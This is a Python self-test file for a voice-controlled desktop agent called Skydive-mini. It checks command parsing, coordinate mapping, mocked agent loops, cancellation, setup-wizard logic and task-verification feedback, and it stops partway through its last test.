"""Headless self-test for Skydive-mini.

Run with:  python agent.py --selftest   (or: skydive-mini.exe --selftest)

Covers, without a mic and without any model:
  1. command parser        (commands.py)
  2. app/website resolver  (actions.py aliases + fuzzy match)
  3. coordinate mapping     (virtual-desktop bounds, clamping)
  4. clipboard round-trip   (wininput.py, incl. unicode)
  5. model-JSON -> command line conversion (agent.py)
  6. mock agent end-to-end  (scripted loop, dry-run: nothing is executed)

Prints one line per check and exits non-zero if anything fails.
"""

import sys
import traceback


_results: list = []


def _check(name: str, fn) -> bool:
    try:
        fn()
        _results.append((name, True, ""))
        print(f"  [ok]   {name}")
    except Exception as e:  # noqa: BLE001
        _results.append((name, False, str(e)))
        print(f"  [FAIL] {name}: {e}")
        traceback.print_exc(limit=3)


# ---------------- 1. parser ----------------

def test_parser() -> None:
    import commands

    cases = [
        ("type hello", "type", {"text": "hello"}),
        ('type "hello world"', "type", {"text": "hello world"}),
        ("press ctrl + s", "press", {"keys": "ctrl+s"}),
        ("press ctrl+shift+esc", "press", {"keys": "ctrl+shift+esc"}),
        ("open youtube", "open", {"name": "youtube"}),
        ("click 100 200", "click", {"x": 100, "y": 200}),
        ("click 100 200 right", "click", {"x": 100, "y": 200,
                                           "button": "right"}),
        ("scroll down", "scroll", {"dy": -3}),
        ("scroll up", "scroll", {"dy": 3}),
        ("say hi", "say", {"text": "hi"}),
        ("done ok", "done", {"text": "ok"}),
        ("fail nope", "fail", {"text": "nope"}),
        ("wait 500", "wait", {"ms": 500}),
        ("move 10 10", "move", {"x": 10, "y": 10}),
        ("drag 1 2 3 4", "drag", {"x1": 1, "y1": 2, "x2": 3, "y2": 4}),
        ("point 5 6", "point", {"x": 5, "y": 6}),
    ]
    for line, verb, expect in cases:
        r = commands.parse_line(line)
        assert r is not None and not isinstance(r, commands.Rejected), \
            f"{line!r} was rejected"
        assert r.verb == verb, f"{line!r}: verb {r.verb} != {verb}"
        for k, v in expect.items():
            assert r.args.get(k) == v, \
                f"{line!r}: arg {k}={r.args.get(k)!r} != {v!r}"

    # prose lines are dropped, not rejected-as-action
    assert commands.parse_line("I will now open the file.") is None

    # degenerate replies are capped (small models emit hundreds of clicks)
    degenerate = "\n".join(["click 100 200"] * 200)
    cmds, rej = commands.parse_lines(degenerate)
    assert len(cmds) == commands.MAX_COMMANDS_PER_RESPONSE, \
        f"cap failed: {len(cmds)} commands"
    assert rej, "truncation should be reported to the model"
    # quoted strings survive smart-quote normalisation
    r = commands.parse_line("type \u201chello\u201d")
    assert r is not None and r.args.get("text") == "hello"


# ---------------- 2. resolver ----------------

def test_resolver() -> None:
    import actions

    exact = [
        ("youtube", "https://www.youtube.com"),
        ("chatgpt", "https://chatgpt.com"),
        ("notepad", "notepad"),
        ("file manager", "explorer"),
    ]
    for name, expect in exact:
        got = actions._resolve_app_name(name)
        assert got == expect, f"{name!r} -> {got!r} != {expect!r}"

    # fuzzy match handles speech mishears
    got = actions._resolve_app_name("fil manager")
    assert got == "explorer", f"fuzzy 'fil manager' -> {got!r}"

    # paths / URLs pass through untouched
    assert actions._resolve_app_name("C:\\Windows") == "C:\\Windows"

    # learned aliases round-trip (in-memory only; no file writes here)
    from unittest.mock import patch
    with patch.object(actions, "_LEARNED", {}), \
            patch.object(actions, "_APP_ALIASES", actions._APP_ALIASES.copy()), \
            patch.object(actions, "_save_learned"):
        actions.add_learned_alias("selftest-site", "https://example.com")
        assert actions._resolve_app_name("selftest-site") == "https://example.com"
        actions.remove_learned_alias("selftest-site")
        assert "selftest-site" not in actions.learned_aliases()


# ---------------- 3. coordinate mapping ----------------

def test_coordinates() -> None:
    import actions

    x0, y0, w, h = actions._virtual_bounds()
    assert w > 0 and h > 0, "virtual bounds must be positive"

    # _xy validates against the virtual desktop: in-bounds passes through,
    # out-of-bounds raises ActionError (the agent tells the model to retry)
    import actions as _a
    x, y = _a._xy({"x": x0 + 10, "y": y0 + 10})
    assert (x, y) == (x0 + 10, y0 + 10), f"in-bounds mapping failed: {x},{y}"
    try:
        _a._xy({"x": x0 - 5000, "y": y0})
        raise AssertionError("out-of-bounds x should raise ActionError")
    except _a.ActionError:
        pass
    try:
        _a._xy({"x": x0, "y": y0 + h + 5000})
        raise AssertionError("out-of-bounds y should raise ActionError")
    except _a.ActionError:
        pass


# ---------------- 4. clipboard ----------------

def test_clipboard() -> None:
    import wininput

    saved = wininput.get_clipboard_text()
    try:
        for text in ("skydive-selftest", "\u00e6\u00f8\u00e5 \u2713", "",
                     "multi\nline"):
            assert wininput.set_clipboard_text(text), "set_clipboard_text failed"
            got = wininput.get_clipboard_text()
            assert got == text, f"round-trip {text!r} -> {got!r}"
    finally:
        if saved is not None:
            wininput.set_clipboard_text(saved)


# ---------------- 5. model JSON -> command line ----------------

def test_json_actions() -> None:
    import agent

    cases = [
        ({"action": "type", "text": "hi"}, "type"),
        ({"action": "click", "x": 10, "y": 20}, "click"),
        ({"action": "press", "keys": "ctrl+s"}, "press"),
        ({"action": "key", "keys": "ctrl+s"}, "press"),
        ({"action": "scroll", "direction": "down"}, "scroll"),
        ({"action": "done", "message": "ok"}, "done"),
        ({"action": "fail", "message": "no"}, "fail"),
    ]
    for act, verb in cases:
        line = agent.json_action_to_line(act)
        assert line and verb in line.lower(), f"{act} -> {line!r}"


# ---------------- 6. mock agent end-to-end ----------------

def test_mock_e2e() -> None:
    """Run the full agent loop with the scripted MOCK_SCRIPT in dry-run
    mode: exercises parsing, dispatch, history and termination without
    touching the mouse/keyboard or any model."""
    import agent
    import overlay

    args = agent.make_args("selftest mock task", dry_run=True, mock=True,
                           headless=True)
    args.fps = 0  # keep the test loop event-driven (no pacing)
    ov = overlay.Overlay()
    try:
        agent.run_agent(args, ov)  # must return without raising
    finally:
        try:
            ov.shutdown()
        except Exception:  # noqa: BLE001
            pass


def test_streaming():
    import agent
    import commands
    from unittest import TestCase
    check = TestCase()
    stream = agent._commands([("cli", .5), ("ck 10 20\npress", .5), (" enter", .5)])
    check.assertEqual([(cmd.verb, scale) for cmd, scale in stream],
                      [("click", .5), ("press", .5)])
    for text, expected in [
        ("note ok\nclick bad\ndone no", 1),
        ("click 1 2\n" * 12, 3),
        ("\n".join(f"note {i}" for i in range(100)), commands.MAX_COMMANDS_PER_RESPONSE)
    ]:
        seen = []
        with check.assertRaises(agent.InvalidReply):
            seen.extend(agent._commands([(text, 1)]))
        check.assertEqual(len(seen), expected)

    def broken():
        yield "note ok\npress ent", 1
        raise OSError("disconnected")

    partial = agent._commands(broken())
    check.assertEqual(next(partial)[0].verb, "note")
    with check.assertRaises(OSError):
        next(partial)
    legacy = agent._commands([('{"action":"done","message":"ok"}', 1)])
    check.assertEqual(next(legacy)[0].verb, "done")


def test_stability():
    import agent
    from PIL import Image
    from unittest.mock import patch, Mock
    from unittest import TestCase
    stop = Mock()
    stop.is_set.return_value = stop.wait.return_value = False
    frames = [(Image.new("RGB", (256, 144), color), (0, 0))
              for color in ("white", "black", "black", "black")]
    with patch.object(agent, "capture_screen", side_effect=frames) as grab:
        agent._wait_for_stability(stop, .4)
        TestCase().assertEqual(grab.call_count, 4)
        stop.wait.return_value = True
        agent._wait_for_stability(stop, .4)
        TestCase().assertEqual(grab.call_count, 4)


def test_voice_pipeline():
    import threading
    import numpy as np
    import voice
    from unittest import TestCase
    from unittest.mock import patch
    check = TestCase()
    gate = voice._SpeechGate()
    quiet = np.zeros(320, dtype=np.int16)
    speech = np.full(320, 1200, dtype=np.int16)
    for frame in [quiet] * 100 + [speech] + [quiet] * 30:
        check.assertIsNone(gate.push(frame, True))
    segments = [result for frame in [speech] * 60 + [quiet] * 25
                if (result := gate.push(frame, True)) is not None]
    check.assertEqual([final for _, final in segments], [False, False, True])
    finals, previews = [], []
    listener = voice.ContinuousListener(finals.append, previews.append)
    stop = threading.Event()
    with patch.object(voice, "_config", return_value={}), \
            patch.object(voice, "_transcribe_whisper", return_value="open notes"), \
            patch.object(voice, "is_speaking", return_value=False) as speaking, \
            patch.object(voice, "is_echo_of_last_spoken", return_value=False) as echo:
        listener._decode(speech, False, stop)
        check.assertEqual(finals, [])
        check.assertEqual(previews, ["open notes"])
        speaking.return_value = True
        listener._decode(speech, True, stop)
        speaking.return_value = False
        echo.return_value = True
        listener._decode(speech, True, stop)
        check.assertEqual(finals, [])
        echo.return_value = False
        listener._decode(speech, True, stop)
        listener._decode(speech, True, stop)
        check.assertEqual(finals, ["open notes"])
    # Echo guard and speaking tail must ride the monotonic clock: a
    # wall-clock jump (NTP resync, DST, manual change) must not disable
    # them or wedge the mic shut.
    import time as _t
    voice.note_spoken("open youtube")
    with patch.object(_t, "time", return_value=_t.time() + 10 ** 9):
        check.assertTrue(voice.is_echo_of_last_spoken("open youtube"))
        voice._speaking_end(0.0)
        check.assertFalse(voice.is_speaking())


def test_screen_mapping():
    import agent
    import commands
    from unittest import TestCase

    assert agent._normalized_coordinates("qwen/qwen3-vl-2b")
    assert not agent._normalized_coordinates("other-vision-model")
    for line, expected in [
        ("click(500,500)", {"x": -640, "y": 360}),
        ("drag 0 0 1000 1000", {"x1": -1280, "y1": 0, "x2": -1, "y2": 719}),
        ("scroll 500 500 0 -3", {"x": -640, "dy": -3}),
        ("rightclick 500 500", {"x": -640, "button": "right"}),
    ]:
        cmd = commands.parse_line(line)
        agent.scale_command(cmd, 2, (-1280, 0), size=(1280, 720), normalized=True)
        assert expected.items() <= cmd.args.items(), cmd
    cmd = commands.parse_line("click 101 202")
    agent.scale_command(cmd, 2, (-1280, 0), size=(1280, 720))
    assert (cmd.args["x"], cmd.args["y"]) == (-1078, 404)
    for normalized in (True, False):
        with TestCase().assertRaises(agent.InvalidReply):
            agent.scale_command(commands.parse_line("click 1001 999"), 1,
                                size=(1280, 720), normalized=normalized)


def test_coordinate_mode_override():
    """The coordinate_mode config override forces the coordinate system
    regardless of the model name, and resets cleanly back to auto."""
    import agent

    original = agent._coord_mode_override
    try:
        # Force normalized: even a pixel-named model is treated as 0-1000.
        agent._coord_mode_override = "normalized"
        assert agent._normalized_coordinates("some-pixel-model") is True
        assert agent._normalized_coordinates("qwen/qwen3-vl-2b") is True

        # Force pixels: even a qwen3vl-named model is treated as pixels.
        agent._coord_mode_override = "pixels"
        assert agent._normalized_coordinates("qwen/qwen3-vl-2b") is False
        assert agent._normalized_coordinates("some-pixel-model") is False

        # Auto (None): the name heuristic is back in control.
        agent._coord_mode_override = None
        assert agent._normalized_coordinates("qwen/qwen3-vl-2b") is True
        assert agent._normalized_coordinates("other-model") is False
    finally:
        agent._coord_mode_override = original


def test_action_recovery():
    """Real loop, generated frames and simulated inputs. Never drive the desktop."""
    from unittest.mock import patch, Mock
    import threading
    import agent
    import actions
    from PIL import Image

    args = agent.make_args("test a task", headless=True, mode="background")
    args.inference = "http"  # test patches VisionClient, not the direct backend
    args.model, args.planner_model, args.action_delay = "qwen3-vl-2b", "", 0
    args.fps = 0  # keep the test loop event-driven (no pacing)
    ctx = actions.Context(native=False)
    overlay = Mock(stop_event=threading.Event())
    frame = Image.new("RGB", (1280, 720))
    trials = [
        (["click 500 500\ntype wrong\ndone", "done verified"],
         ["click", "done"], ["clicked", "DONE: verified"], "done"),
        (["press enter\ntype wrong\ndone", "fail blocked"],
         ["press", "fail"], ["ERROR performing press: refused", "FAIL: blocked"], "error"),
        (["click 500 500"] * 3, ["click"], ["clicked"], "error"),
        (["type secret\npress enter\ndone"], ["type"],
         ["ERROR: user refused the confirmation"], "error"),
        (["press enter", "fail blocked"], ["press", "fail"],
         ["ERROR: unknown key", "FAIL: blocked"], "error"),
    ]
    for replies, verbs, results, severity in trials:
        overlay.reset_mock()
        args.max_steps = len(replies)
        def stream(*unused):
            yield replies.pop(0), 1.0
        with patch.object(agent, "capture_screen", return_value=(frame, (0, 0))), \
                patch.object(agent, "_foreground_id", return_value=1), \
                patch.object(agent.VisionClient, "stream_vision", stream), \
                patch.object(actions, "execute_command", side_effect=results) as execute:
            agent._run_task(args, overlay, ctx)
            assert [call.args[0].verb for call in execute.call_args_list] == verbs
            assert overlay.post_status.call_args.kwargs.get("severity") == severity
            assert not replies


def test_controls():
    import agent
    import actions
    import commands
    import instant
    from unittest import TestCase
    from unittest.mock import patch
    assert instant.match("press control shift T") == ["press ctrl+shift+t"]
    assert instant.match("press page down") == ["press pagedown"]
    with patch.object(agent, "load_config", return_value={"mode": "drive"}):
        assert agent.make_args("demo", mode="guide").mode == "guide"
    with patch.object(actions, "ctx_native", return_value=True), \
            patch.object(actions.wininput, "mouse_move", return_value=False), \
            patch.object(actions.wininput, "mouse_click") as click:
        with TestCase().assertRaises(actions.ActionError):
            actions.execute_command(commands.parse_line("click 1 2"), actions.Context())
        click.assert_not_called()


def test_cancellation():
    import threading
    from concurrent.futures import ThreadPoolExecutor
    from unittest.mock import Mock
    from PIL import Image
    import agent
    import gui

    app = gui.Launcher(None)
    app._agent_running = True
    app._on_voice("Stop.")
    assert app.stop_event.is_set() and app._voice_queue.empty()
    app.stop_event.clear()
    app._on_voice("Use the second tab")
    assert app._voice_queue.get_nowait() == "Use the second tab"
    # Stop while the HTTP worker has not provided a first token.
    started, finish = threading.Event(), threading.Event()
    def delayed(*args):
        started.set()
        finish.wait(2)
        yield "click 100 200\n", 1.0
    model = Mock(stream_vision=delayed)
    stop = threading.Event()
    stream = agent._response(model, "task", Image.new("RGB", (320, 240)), 1, stop)
    with ThreadPoolExecutor(max_workers=1) as pool:
        result = pool.submit(list, stream)
        try:
            assert started.wait(1)
            stop.set()
            assert result.result(timeout=.5) == []
        finally:
            finish.set()


def test_capture_and_cursor():
    import agent
    import cursor
    from PIL import Image
    from unittest.mock import Mock
    # Only dimensions are checked. No screenshots are stored or sent.
    for width in (160, 1280, 160):
        frame, origin = agent.capture_screen(width)
        assert frame.width <= width and frame.height > 0 and len(origin) == 2
        assert agent._frame_hash(frame)
        del frame
    frame = Image.new("RGB", (128, 72), "white")
    frame.info["screen_size"] = (1280, 720)
    panel = Mock()
    panel.overlay_bounds.return_value = (-1180, 100, 320, 120)
    agent._mask_overlay(frame, (-1280, 0), panel)
    assert frame.getpixel((15, 15)) != (255, 255, 255)
    assert frame.getpixel((50, 50)) == (255, 255, 255)
    pointer = cursor._pointer(88)
    assert cursor._feedback(pointer, 1, "left") is pointer
    assert cursor._feedback(pointer, .5, "left").size == pointer.size


def test_setup_wizard():
    """The setup wizard's config logic must be importable headless and
    merge selections without clobbering untouched settings."""
    import wizard
    from unittest import TestCase
    check = TestCase()
    check.assertTrue(wizard.needs_setup({}))
    check.assertFalse(wizard.needs_setup({"setup_done": True}))
    check.assertTrue(wizard.needs_setup({"setup_done": False}))
    # language table sanity
    check.assertEqual(wizard.LANGUAGES[0], ("English", "en"))
    codes = [c for _n, c in wizard.LANGUAGES]
    check.assertIn("en", codes)
    check.assertIn("no", codes)
    check.assertIn("base", [s for s, _h in wizard.WHISPER_SIZES])
    # merge semantics: None skips, existing keys survive, setup_done set
    cfg = {"model": "x", "language": "en", "keep": 1}
    out = wizard.apply_selections(cfg, {"language": None,
                                         "whisper_model": "small"})
    check.assertEqual(out["language"], "en")       # None did not clobber
    check.assertEqual(out["whisper_model"], "small")
    check.assertEqual(out["keep"], 1)
    check.assertEqual(out["model"], "x")
    check.assertTrue(out["setup_done"])
    check.assertNotIn("whisper_model", cfg)        # original untouched
    check.assertNotIn("setup_done", cfg)
    # --- detection -> recommendation mapping (pure) ---
    # GGUF models on disk -> direct mode, vision model preferred
    rec = wizard.recommend({}, {"gguf_models": ["qwen3-4b", "qwen3-vl-8b"],
                                "ram_gb": 32})
    check.assertEqual(rec["inference"], "direct")
    check.assertEqual(rec["model"], "qwen3-vl-8b")   # VL preferred
    check.assertEqual(rec["whisper_model"], "small")  # >=16 GB RAM
    # no models but a reachable server -> HTTP mode
    rec = wizard.recommend({}, {"gguf_models": [], "lmstudio": True,
                                "ram_gb": 8})
    check.assertEqual(rec["inference"], "http")
    check.assertEqual(rec["whisper_model"], "small")  # >=8 GB RAM
    # nothing detected -> safe defaults, never raises
    rec = wizard.recommend({}, {})
    check.assertEqual(rec["inference"], "http")
    check.assertEqual(rec["whisper_model"], "tiny")   # low/unknown RAM
    check.assertTrue(rec["confirmations"])
    check.assertTrue(rec["learn_mode"])
    # existing explicit config wins over recommendations
    rec = wizard.recommend({"whisper_model": "medium",
                            "inference": "http",
                            "model": "my-model"},
                           {"gguf_models": ["qwen3-vl-8b"], "ram_gb": 64})
    check.assertEqual(rec["whisper_model"], "medium")
    check.assertEqual(rec["model"], "my-model")
    check.assertEqual(rec["inference"], "http")
    # best_gguf_model edge cases
    check.assertEqual(wizard.best_gguf_model([]), "")
    check.assertEqual(wizard.best_gguf_model(["solo"]), "solo")
    check.assertEqual(wizard.best_gguf_model(["llama-8b", "vl-2b"]), "vl-2b")
    # detect_environment runs injected probes and guards failures
    det = wizard.detect_environment(probes={
        "mic": lambda: 2, "tts": lambda: 5,
        "gguf": lambda: ["m1"], "lmstudio": lambda: True,
        "internet": lambda: False})
    check.assertEqual(det["mic"], 2)
    check.assertEqual(det["tts_voices"], 5)
    check.assertEqual(det["gguf_models"], ["m1"])
    check.assertTrue(det["lmstudio"])
    check.assertFalse(det["internet"])
    # a raising probe becomes None, not a crash (all probes injected so the
    # selftest never touches real hardware or the network)
    def boom():
        raise RuntimeError("no mic here")
    quiet = {"mic": boom, "tts": lambda: 0, "gguf": lambda: [],
             "lmstudio": lambda: False, "internet": lambda: False}
    det = wizard.detect_environment(probes=quiet)
    check.assertIsNone(det["mic"])
    # RAM probe is safe headless
    check.assertLessEqual(wizard.total_ram_gb(), 1024)


def test_atomic_json_write():
    """Config/alias persistence must never leave a half-written file or a
    stray temp file behind."""
    import actions
    import json
    import os
    import tempfile
    from unittest import TestCase
    check = TestCase()
    with tempfile.TemporaryDirectory() as d:
        path = os.path.join(d, "cfg.json")
        actions.atomic_write_json(path, {"a": 1, "æ": "öland"})
        check.assertEqual(json.loads(open(path, encoding="utf-8").read()),
                          {"a": 1, "æ": "öland"})
        actions.atomic_write_json(path, {"a": 2})
        check.assertEqual(json.loads(open(path, encoding="utf-8").read()),
                          {"a": 2})
        check.assertEqual([f for f in os.listdir(d) if f != "cfg.json"], [])


def test_http_error_detail():
    """A 4xx/5xx from the model server must carry the server's explanation,
    not a bare status line."""
    import vision
    import requests
    from unittest import TestCase
    from unittest.mock import Mock
    check = TestCase()
    bad = Mock()
    bad.status_code = 400
    bad.reason = "Bad Request"
    bad.text = '{"error": "this model does not support images"}'
    bad.raise_for_status.side_effect = requests.HTTPError("400")
    try:
        vision._raise_with_body(bad)
        check.fail("expected HTTPError")
    except requests.HTTPError as e:
        check.assertIn("does not support images", str(e))
    # A 200 must pass through untouched.
    ok = Mock()
    ok.raise_for_status.return_value = None
    vision._raise_with_body(ok)


def test_multi_part_note():
    """Tasks bundling several actions get a checklist reminder; single-part
    tasks do not."""
    import agent
    from unittest import TestCase
    check = TestCase()
    note = agent._multi_part_note("open youtube and search for mrbeast")
    check.assertIn("2 parts", note)
    check.assertIn("open youtube", note)
    check.assertIn("search for mrbeast", note)
    check.assertEqual(agent._multi_part_note("open notepad"), "")
    check.assertEqual(agent._multi_part_note(""), "")
    check.assertIn("3 parts", agent._multi_part_note(
        "open paint, draw a circle, then save it"))


def test_planning():
    import agent
    import threading
    from PIL import Image
    from unittest.mock import Mock
    img = Image.new("RGB", (1280, 720))
    move = Mock(model="qwen3-vl-2b", max_image_width=1280)
    plan = Mock()
    plan.stream_vision.side_effect = lambda *a: (v for v in [("target Search field\n", 1)])
    move.stream_vision.side_effect = lambda *a: (v for v in [("click 250 800\n", 1)])
    with agent.closing(agent._response(move, "find", img, 1, threading.Event(), plan)) as stream:
        assert next(stream)[0].verb == "click"
    assert move.stream_vision.call_args.args[2] is plan.stream_vision.call_args.args[2]
    assert "Search field" in move.stream_vision.call_args.args[1]


def test_direct_backend():
    """Direct (in-process) model backend wiring.

    Checks the client interface and model resolution without loading any
    weights, so it passes on machines with no GGUF models downloaded.
    """
    import localmodel
    import agent
    from types import SimpleNamespace
    client = localmodel.LocalModelClient("")
    for attr in ("list_models", "chat_vision", "stream_vision"):
        assert callable(getattr(client, attr)), attr
    assert client.base_url == "direct"
    args = SimpleNamespace(inference="direct", model="qwen3-vl-2b",
                           gguf=None, n_gpu_layers=-1, n_ctx=8192,
                           max_image_width=1280, main_gpu=None)
    made = agent.make_client(args)
    assert isinstance(made, localmodel.LocalModelClient)
    # Resolution works when at least one GGUF model exists on disk.
    names = client.list_models()
    if names:
        found = localmodel.find_gguf(names[0])
        assert found is not None and found.is_file()
        assert found.suffix.lower() == ".gguf"


def test_gguf_lookup():
    """find_gguf must resolve plain names AND HuggingFace-style
    "owner/name" references against a models directory."""
    import localmodel
    import os
    import tempfile
    from pathlib import Path
    with tempfile.TemporaryDirectory() as d:
        root = Path(d) / ".lmstudio" / "models"
        model_dir = root / "lmstudio-community" / "Qwen3-VL-8B-Instruct-GGUF"
        model_dir.mkdir(parents=True)
        main = model_dir / "Qwen3-VL-8B-Instruct-Q4_K_M.gguf"
        main.write_bytes(b"fake")
        (model_dir / "mmproj-Qwen3-VL-8B-Instruct-F16.gguf").write_bytes(b"fake")
        old = os.environ.get("USERPROFILE")
        os.environ["USERPROFILE"] = d
        try:
            assert localmodel.find_gguf("qwen3-vl-8b") == main
            # HF-style owner/repo reference must resolve too
            assert localmodel.find_gguf("qwen/qwen3-vl-8b") == main
            # unknown names resolve to None, not a wrong file
            assert localmodel.find_gguf("totally-unknown-model-xyz") is None
        finally:
            if old is None:
                os.environ.pop("USERPROFILE", None)
            else:
                os.environ["USERPROFILE"] = old


def test_classify_result():
    """The agent loop's outcome contract: refusals are distinct from
    generic errors, and only DONE:/FAIL: are terminal."""
    import actions
    assert actions.classify_result("DONE: opened Notepad") == "done"
    assert actions.classify_result("FAIL: no such button") == "fail"
    assert actions.classify_result("ERROR: refused by safety gate (delete)") == "refused"
    assert actions.classify_result("ERROR: user refused the confirmation (counts as no)") == "refused"
    assert actions.classify_result("ERROR performing click: boom") == "error"
    assert actions.classify_result("ERROR: unknown key") == "error"
    assert actions.classify_result("clicked (10, 20)") == "ok"
    assert actions.classify_result("[dry-run] would perform: click 1 2") == "ok"
    assert actions.classify_result("GUIDE: would click 1 2 (guide mode never acts)") == "ok"
    assert actions.classify_result(None) == "ok"  # defensive: non-string


def test_partial_stream_not_executed():
    """An interrupted stream must not execute a truncated final line."""
    import threading
    import agent
    from unittest.mock import Mock
    from PIL import Image

    def broken(*args):
        yield "click 100 200\n", 1.0
        yield "type \"trunc", 1.0  # partial line, no newline
        raise RuntimeError("connection dropped")

    model = Mock(stream_vision=broken)
    yielded = []
    try:
        for cmd, _scale in agent._response(model, "task", Image.new("RGB", (320, 240)), 1, threading.Event()):
            yielded.append(cmd.verb)
    except RuntimeError:
        pass
    else:
        raise AssertionError("interrupted stream should raise, not end cleanly")
    assert yielded == ["click"], yielded  # only the complete line was yielded


def test_invalid_reply_continues():
    """An out-of-range coordinate raises InvalidReply; the task must
    continue on the next step instead of crashing or stopping."""
    from unittest.mock import patch, Mock
    import threading
    import agent
    import actions
    from PIL import Image

    args = agent.make_args("test a task", headless=True, mode="background")
    args.inference = "http"
    args.model, args.planner_model, args.action_delay = "qwen3-vl-2b", "", 0
    args.fps = 0
    args.max_steps = 2
    ctx = actions.Context(native=False)
    overlay = Mock(stop_event=threading.Event())
    frame = Image.new("RGB", (1280, 720))
    replies = ["click 99999 99999\n", "done recovered"]
    def stream(*unused):
        yield replies.pop(0), 1.0
    with patch.object(agent, "capture_screen", return_value=(frame, (0, 0))), \
            patch.object(agent, "_foreground_id", return_value=1), \
            patch.object(agent.VisionClient, "stream_vision", stream), \
            patch.object(actions, "execute_command", return_value="DONE: recovered") as execute:
        agent._run_task(args, overlay, ctx)
    assert [call.args[0].verb for call in execute.call_args_list] == ["done"]
    assert overlay.post_status.call_args.kwargs.get("severity") == "done"
    assert not replies


def test_stop_releases_held_keys():
    """Stopping mid-response after a `hold` must release held keys
    promptly, not only when run_agent's finally runs."""
    from unittest.mock import patch, Mock
    import threading
    import agent
    import actions
    from PIL import Image

    args = agent.make_args("test a task", headless=True, mode="background")
    args.inference = "http"
    args.model, args.planner_model, args.action_delay = "qwen3-vl-2b", "", 0
    args.fps = 0
    args.max_steps = 3
    ctx = actions.Context(native=False)
    stop = threading.Event()
    overlay = Mock(stop_event=stop)
    frame = Image.new("RGB", (1280, 720))
    def stream(*unused):
        yield "hold ctrl\n", 1.0
        stop.set()  # user stops while the next command is in flight
        yield "click 10 10\n", 1.0
    def fake_execute(cmd, _ctx):
        if cmd.verb == "hold":
            _ctx._held_keys.add(0x11)  # VK_CONTROL
            return "hold 'ctrl'"
        return "clicked (10, 10)"
    with patch.object(agent, "capture_screen", return_value=(frame, (0, 0))), \
            patch.object(agent, "_foreground_id", return_value=1), \
            patch.object(agent.VisionClient, "stream_vision", stream), \
            patch.object(actions, "execute_command", side_effect=fake_execute):
        agent._run_task(args, overlay, ctx)
    assert not ctx._held_keys, "held keys must be released on stop"


def test_planner_subgoals():
    """A multi-part task: an early `done` with pending subgoals is
    rejected once; the task completes only after every part is acted on."""
    from unittest.mock import patch, Mock
    import threading
    import agent
    import actions
    from PIL import Image

    args = agent.make_args("open youtube and search for mrbeast", headless=True,
                           mode="background")
    args.inference = "http"
    args.model, args.planner_model, args.action_delay = "qwen3-vl-2b", "", 0
    args.fps = 0
    args.max_steps = 4
    ctx = actions.Context(native=False)
    overlay = Mock(stop_event=threading.Event())
    frame = Image.new("RGB", (1280, 720))
    # The loop re-observes after a non-move/type action, so the final
    # `done` must arrive in its own response.
    replies = ["open youtube.com\n", "done early",
               "type mrbeast\npress enter", "done verified"]
    results = ["opened 'youtube.com'", "DONE: early", "typed [typed 7 chars: text]",
               "pressed 'enter'", "DONE: verified"]
    def stream(*unused):
        yield replies.pop(0), 1.0
    with patch.object(agent, "capture_screen", return_value=(frame, (0, 0))), \
            patch.object(agent, "_foreground_id", return_value=1), \
            patch.object(agent.VisionClient, "stream_vision", stream), \
            patch.object(actions, "execute_command", side_effect=results) as execute:
        agent._run_task(args, overlay, ctx)
    assert [call.args[0].verb for call in execute.call_args_list] == [
        "open", "done", "type", "press", "done"]
    assert overlay.post_status.call_args.kwargs.get("severity") == "done"
    assert not replies  # every scripted reply was consumed


def test_retry_budget():
    """Three failures on the current subgoal end the task with an honest
    FAIL naming the subgoal — no fourth attempt."""
    from unittest.mock import patch, Mock
    import threading
    import agent
    import actions
    from PIL import Image

    args = agent.make_args("open youtube and search for mrbeast", headless=True,
                           mode="background")
    args.inference = "http"
    args.model, args.planner_model, args.action_delay = "qwen3-vl-2b", "", 0
    args.fps = 0
    args.max_steps = 6
    ctx = actions.Context(native=False)
    overlay = Mock(stop_event=threading.Event())
    frame = Image.new("RGB", (1280, 720))
    def stream(*unused):
        yield "click 1 2\n", 1.0
    with patch.object(agent, "capture_screen", return_value=(frame, (0, 0))), \
            patch.object(agent, "_foreground_id", return_value=1), \
            patch.object(agent.VisionClient, "stream_vision", stream), \
            patch.object(actions, "execute_command", return_value="ERROR: boom") as execute:
        agent._run_task(args, overlay, ctx)
    assert execute.call_count == 3, execute.call_count
    assert any("open youtube" in str(call) for call in overlay.post_status.call_args_list)


def test_verify_window_appeared():
    """Deterministic open verification: new window -> True; none -> False."""
    from unittest.mock import patch
    import agent
    import wininput
    with patch.object(wininput, "list_visible_windows",
                      return_value=[(1, 100, "Notepad")]):
        assert agent._verify_window_appeared({1}, timeout=0.3) is False
        assert agent._verify_window_appeared(set(), timeout=0.3) is True
    assert agent._nav_host_from_raw('type "https://www.example.com/x"') == "www.example.com"
    assert agent._nav_host_from_raw('type "example.com"') == "example.com"
    assert agent._nav_host_from_raw('type "hello world"') is None


def test_open_unverified_feedback():
    """Live open with no new window: feedback is posted, task continues."""
    from unittest.mock import patch, Mock
    import threading
    import agent
    import actions
    from PIL import Image

    # Task phrasing avoids the instant-command path so the model loop runs.
    args = agent.make_args("launch the notepad application", headless=True,
                           mode="background")
    args.inference = "http"
    args.model, args.planner_model, args.action_delay = "qwen3-vl-2b", "", 0
    args.fps = 0
    args.max_steps = 2
    ctx = actions.Context(native=False)  # dry_run=False -> live
    overlay = Mock(stop_event=threading.Event())
    frame = Image.new("RGB", (1280, 720))
    replies = ["open notepad\n", "done verified"]
    def stream(*unused):
        yield replies.pop(0), 1.0
    with patch.object(agent, "capture_screen", return_value=(frame, (0, 0))), \
            patch.object(agent, "_foreground_id", return_value=1), \
            patch.object(agent.VisionClient, "stream_vision", stream), \
            patch.object(actions, "execute_command", side_effect=[
                "opened 'notepad'", "DONE: verified"]), \
            patch.object(agent.wininput, "list_visible_windows", return_value=[]), \
            patch.object(agent, "_verify_window_appeared", return_value=False):
        agent._run_task(args, overlay, ctx)
    assert any("Open unverified" in str(call)
               for call in overlay.post_status.call_args_list)
    assert overlay.post_status.call_args.kwargs.get("severity") == "done"


def test_nav_unverified_feedback():
    """Typing a URL then Enter with a mismatched foreground title posts
    navigation-unverified feedback instead of claiming success."""
    from unittest.mock import patch, Mock
    import threading
    import agent
    import actions
    from PIL import Image

    args = agent.make_args("go to example.com", headless=True, mode="background")
    args.inference = "http"
    args.model, args.planner_model, args.action_delay = "qwen3-vl-2b", "", 0
    args.fps = 0
    args.max_steps = 2
    ctx = actions.Context(native=False)
    overlay = Mock(stop_event=threading.Event())
    frame = Image.new("RGB", (1280, 720))
    replies = ['type "example.com"\npress enter', "done ok"]
    def stream(*unused):
        yield replies.pop(0), 1.0
    with patch.object(agent, "capture_screen", return_value=(frame, (0, 0))), \
            patch.object(agent, "_foreground_id", return_value=1), \
            patch.object(agent.VisionClient, "stream_vision", stream), \
